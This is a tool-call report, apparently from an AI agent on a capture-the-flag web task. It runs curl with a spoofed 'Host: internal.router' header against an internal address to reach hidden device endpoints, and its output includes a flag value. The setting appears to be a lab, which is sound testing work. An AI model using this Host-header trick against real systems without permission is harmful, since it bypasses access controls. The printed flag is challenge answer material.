# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MrOYcqPNyIsT6HGhWF54Yhe5FX
- **Identifier**: fetch_flag_device

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: 'echo ''=== /devices/flag ===''; curl -s -m 5 -H ''Host: internal.router'' http://172.23.0.3:80/devices/flag; echo; echo ''=== /devices/flag/status ===''; curl -s -m 5 -H ''Host: internal.router'' http://172.23.0.3:80/devices/flag/status'
runtime_id: 8e726961-be6c-4e6c-936d-dd85613c8bf6
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 59,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
=== /devices/flag ===
<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>

=== /devices/flag/status ===

Chip Booting Process:

Booting chip...
Version: N/A
Firmware: N/A

Initializing hardware...
Status: Not available yet

Checking internal components...
Status: Not available yet

Checking flag value...
Flag: flag{c8653e63-3018-4dcb-8f8e-eb473ca2a2e4}

Chip status is not available yet.
[info] Process observation complete in 59ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/121_bash_fetch_flag_device/manifest.json)
